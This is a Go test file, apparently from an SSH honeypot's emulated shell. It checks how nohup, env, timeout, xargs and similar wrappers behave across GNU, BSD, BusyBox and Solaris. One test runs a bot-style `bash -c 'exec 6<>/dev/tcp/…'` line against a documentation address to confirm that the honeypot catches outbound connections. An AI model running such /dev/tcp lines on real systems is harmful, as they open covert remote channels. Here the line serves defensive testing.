package posixcmd

import (
	"context"
	"errors"
	"io"
	"io/fs"
	"strings"
	"testing"
	"testing/synctest"

	"github.com/tstromberg/confuSSHion/pkg/shell"
	"github.com/tstromberg/confuSSHion/pkg/vfs"
)

// wrapShell returns a shell on a small system of w's kind.
func wrapShell(t *testing.T, w wrapper) (sh *shell.Shell, out, errs *strings.Builder) {
	t.Helper()
	dir := &vfs.Node{Mode: fs.ModeDir | 0o755, Owner: "root", Group: "root"}
	nodes := map[string]*vfs.Node{
		"/": dir, "/bin": dir, "/etc": dir, "/dev": dir, "/root": dir,
		"/dev/null":   {Mode: fs.ModeDevice | fs.ModeCharDevice | 0o666, Owner: "root", Group: "root"},
		"/ro":         {Mode: fs.ModeDir | 0o555, Owner: "root", Group: "root"},
		"/tmp":        {Mode: fs.ModeDir | fs.ModeSticky | 0o777, Owner: "root", Group: "root"},
		"/home":       dir,
		"/home/u":     {Mode: fs.ModeDir | 0o755, Owner: "u", Group: "u"},
		"/etc/passwd": {Mode: 0o644, Owner: "root", Group: "root", Data: []byte("root:x:0:0::/root:/bin/sh\nu:x:1000:1000::/home/u:/bin/sh\n")},
	}
	cmds := make(map[string]shell.Command)
	portable := PortableCommands()
	w.commands(portable)
	portable["sh"], portable["bash"] = shell.Bash, shell.Bash
	for name, fn := range portable {
		nodes["/bin/"+name] = &vfs.Node{Mode: 0o755, Owner: "root", Group: "root", Size: 4096}
		cmds["/bin/"+name] = fn
	}
	base, err := vfs.NewBase(nodes)
	if err != nil {
		t.Fatal(err)
	}
	sh = shell.New(&vfs.FS{Base: base, Over: vfs.NewOverlay(nil), User: "u", Group: "u"}, 100, "/home/u",
		map[string]string{"PATH": "/bin", "HOME": "/home/u", "LANG": "C.UTF-8"})
	sh.Cmds = cmds
	out, errs = &strings.Builder{}, &strings.Builder{}
	sh.Stdin, sh.Stdout, sh.Stderr = strings.NewReader(""), out, errs
	return sh, out, errs
}

// TestWrapperErrors checks the wording of failures, which was taken from
// coreutils 9.x and util-linux 2.4x on Linux, and from FreeBSD 15.1.
func TestWrapperErrors(t *testing.T) {
	const enoent, eacces = ": No such file or directory\n", ": Permission denied\n"
	for _, tt := range []struct {
		name string
		w    wrapper
		cmd  string
		want string
		code int
	}{
		{"gnu", gnuWrapper, "nohup nope", "nohup: failed to run command 'nope'" + enoent, 127},
		{"gnu", gnuWrapper, "nohup /etc/passwd", "nohup: failed to run command '/etc/passwd'" + eacces, 126},
		{"gnu", gnuWrapper, "nohup /etc", "nohup: failed to run command '/etc'" + eacces, 126},
		{"gnu", gnuWrapper, "nohup", "nohup: missing operand\nTry 'nohup --help' for more information.\n", 125},
		{"gnu", gnuWrapper, "env nope", "env: ‘nope’" + enoent, 127},
		{"gnu", gnuWrapper, "LANG=C env nope", "env: 'nope'" + enoent, 127},
		{"gnu", gnuWrapper, "env -i nope", "env: ‘nope’" + enoent, 127},
		{"gnu", gnuWrapper, "nice -n 5 nope", "nice: ‘nope’" + enoent, 127},
		{"gnu", gnuWrapper, "timeout 5 nope", "timeout: failed to run command ‘nope’" + enoent, 127},
		{"gnu", gnuWrapper, "timeout 5", "Try 'timeout --help' for more information.\n", 125},
		{"gnu", gnuWrapper, "timeout nope x", "timeout: invalid time interval ‘nope’\nTry 'timeout --help' for more information.\n", 125},
		{"gnu", gnuWrapper, "stdbuf -oL nope", "stdbuf: failed to run command ‘nope’" + enoent, 127},
		{"gnu", gnuWrapper, "stdbuf -oL", "stdbuf: missing operand\nTry 'stdbuf --help' for more information.\n", 125},
		{"gnu", gnuWrapper, "setsid -w nope", "setsid: failed to execute nope" + enoent, 127},
		{"gnu", gnuWrapper, "setsid", "setsid: no command specified\nTry 'setsid --help' for more information.\n", 1},
		{"gnu", gnuWrapper, "ionice -c3 /etc/passwd", "ionice: failed to execute /etc/passwd" + eacces, 126},
		{"gnu", gnuWrapper, "ionice -c3", "ionice: bad usage\nTry 'ionice --help' for more information.\n", 1},
		{"gnu", gnuWrapper, "echo a | xargs nope", "xargs: nope" + enoent, 127},
		{"bsd", bsdWrapper, "nohup nope", "nohup: nope" + enoent, 127},
		{"bsd", bsdWrapper, "nohup", "usage: nohup [--] utility [arguments]\n", 127},
		{"bsd", bsdWrapper, "env /etc", "env: /etc" + eacces, 126},
		{"bsd", bsdWrapper, "nice", "usage: nice [-n increment] utility [argument ...]\n", 1},
		{"bsd", bsdWrapper, "timeout 5 nope", "timeout: exec(nope)" + enoent, 127},
		{"bsd", bsdWrapper, "stdbuf -oL nope", "stdbuf: nope" + enoent, 2},
		{"busybox", busyBoxWrapper, "nohup nope", "nohup: can't execute 'nope'" + enoent, 127},
		{"busybox", busyBoxWrapper, "echo a | xargs nope", "xargs: nope" + enoent, 127},
		{"solaris", solarisWrapper, "nohup nope", "nohup: nope" + enoent, 127},
	} {
		sh, out, errs := wrapShell(t, tt.w)
		if code := sh.RunCommand(t.Context(), tt.cmd); code != tt.code || errs.String() != tt.want || out.Len() > 0 {
			t.Errorf("%s %q = %d %q %q, want %d %q", tt.name, tt.cmd, code, out, errs, tt.code, tt.want)
		}
	}
}

func TestWrapperRuns(t *testing.T) {
	for _, tt := range []struct {
		cmd, want string
		code      int
	}{
		{"nohup echo 'a  b' c", "a  b c\n", 0},
		{"env X=1 sh -c 'echo $X $HOME'", "1 /home/u\n", 0},
		{"env -u HOME sh -c 'echo [$HOME]'", "[]\n", 0},
		{"env -i sh -c 'echo [$HOME]'", "[]\n", 0},
		{"env -C /tmp pwd", "/tmp\n", 0},
		{"env -S 'echo a  b' c", "a b c\n", 0},
		{"env -i A=1 env", "A=1\n", 0},
		{"timeout 5 sh -c 'exit 3'", "", 3},
		{"timeout 1 sleep 5", "", 124},
		{"timeout -k 1 0.5m sleep 5", "", 0},
		{"stdbuf -oL -e0 echo x", "x\n", 0},
		{"setsid nice -n 19 ionice -c3 echo y", "y\n", 0},
		{"echo 'a b' | nohup cat", "a b\n", 0},
		{"printf 'a b\\nc' | xargs", "a b c\n", 0},
		{"printf 'a b\\nc' | xargs -n1 echo -", "- a\n- b\n- c\n", 0},
		{"printf 'a b\\nc\\n' | xargs -I{} echo '<{}>'", "<a b>\n<c>\n", 0},
		{"printf 'a b\\nc d\\n' | xargs -L1 echo -", "- a b\n- c d\n", 0},
		{"printf 'a,b' | xargs -d, -n 1 echo", "a\nb\n", 0},
		{"printf \"'a  b' c\" | xargs -n1 echo", "a  b\nc\n", 0},
		{"printf 'a b\\0c\\0' | xargs -0 -n1 echo", "a b\nc\n", 0},
		{"xargs echo none </dev/null", "none\n", 0},
		{"xargs -r echo none </dev/null", "", 0},
		{"echo 1 | xargs false", "", 123},
		{"screen -dmS job echo hidden", "", 0},
		{"tmux new-session -d -s x 'echo hidden'", "", 0},
	} {
		synctest.Test(t, func(t *testing.T) {
			sh, out, errs := wrapShell(t, gnuWrapper)
			if code := sh.RunCommand(t.Context(), tt.cmd); code != tt.code || out.String() != tt.want || errs.Len() > 0 {
				t.Errorf("%q = %d %q %q, want %d %q", tt.cmd, code, out, errs, tt.code, tt.want)
			}
		})
	}
}

// TestWrappersKeepHooks checks that a program run by another program can
// still connect out, as bots do with `nohup bash -c "exec 6<>/dev/tcp/…"`.
func TestWrappersKeepHooks(t *testing.T) {
	for _, prefix := range []string{
		"", "nohup", "env", "env A=1", "nice", "ionice -c3", "timeout 5", "stdbuf -oL", "setsid", "echo x | xargs", "nohup setsid env",
	} {
		sh, _, errs := wrapShell(t, gnuWrapper)
		var dialed string
		sh.OpenTCP = func(_ context.Context, _ *vfs.FS, host, port string) (io.ReadWriteCloser, error) {
			dialed = host + ":" + port
			return nil, errors.New("Connection refused")
		}
		sh.RunCommand(t.Context(), prefix+` bash -c 'exec 6<>/dev/tcp/192.0.2.1/60000'`)
		if dialed != "192.0.2.1:60000" {
			t.Errorf("%q: dialed %q, stderr %q", prefix, dialed, errs)
		}
	}
}

// TestNohupStreams checks where nohup's output goes, and what it says, by
// which of its streams are a terminal.
func TestNohupStreams(t *testing.T) {
	for _, tt := range []struct {
		name          string
		w             wrapper
		in, out, errs bool
		dir           string
		stdout        string
		stderr        string
		file          string
	}{
		{"none", gnuWrapper, false, false, false, "/home/u", "hi\n", "", ""},
		{"all", gnuWrapper, true, true, true, "/home/u", "", "nohup: ignoring input and appending output to 'nohup.out'\n", "/home/u/nohup.out"},
		{"no stdin", gnuWrapper, false, true, true, "/home/u", "", "nohup: appending output to 'nohup.out'\n", "/home/u/nohup.out"},
		{"stdin", gnuWrapper, true, false, false, "/home/u", "hi\n", "nohup: ignoring input\n", ""},
		{"stdin and stderr", gnuWrapper, true, false, true, "/home/u", "hi\n", "nohup: ignoring input and redirecting stderr to stdout\n", ""},
		{
			"home", gnuWrapper, true, true, true, "/ro", "",
			"nohup: failed to open 'nohup.out': Permission denied\nnohup: ignoring input and appending output to '/home/u/nohup.out'\n",
			"/home/u/nohup.out",
		},
		{"bsd", bsdWrapper, true, true, true, "/home/u", "", "appending output to nohup.out\n", "/home/u/nohup.out"},
		{"netbsd", netBSDWrapper, true, true, true, "/home/u", "", "sending output to nohup.out\n", "/home/u/nohup.out"},
		{"busybox", busyBoxWrapper, true, true, true, "/home/u", "", "nohup: appending output to nohup.out\n", "/home/u/nohup.out"},
		{"solaris", solarisWrapper, true, true, true, "/home/u", "", "Sending output to nohup.out\n", "/home/u/nohup.out"},
	} {
		t.Run(tt.name, func(t *testing.T) {
			sh, out, errs := wrapShell(t, tt.w)
			sh.Dir = tt.dir
			if tt.in {
				sh.Stdin = &shell.TerminalReader{Reader: sh.Stdin}
			}
			if tt.out {
				sh.Stdout = &shell.TerminalWriter{Writer: out}
			}
			if tt.errs {
				sh.Stderr = &shell.TerminalWriter{Writer: errs}
			}
			if code := sh.RunCommand(t.Context(), "nohup echo hi"); code != 0 || out.String() != tt.stdout || errs.String() != tt.stderr {
				t.Errorf("nohup = %d %q %q, want %q %q", code, out, errs, tt.stdout, tt.stderr)
			}
			if tt.file == "" {
				return
			}
			n, err := sh.FS.Stat(tt.file)
			if data, _ := sh.FS.ReadFile(tt.file); err != nil || string(data) != "hi\n" || n.Mode.Perm() != 0o600 { //nolint:errcheck // as err
				t.Errorf("%s = %q, mode %v, %v", tt.file, data, n.Mode, err)
			}
		})
	}
}
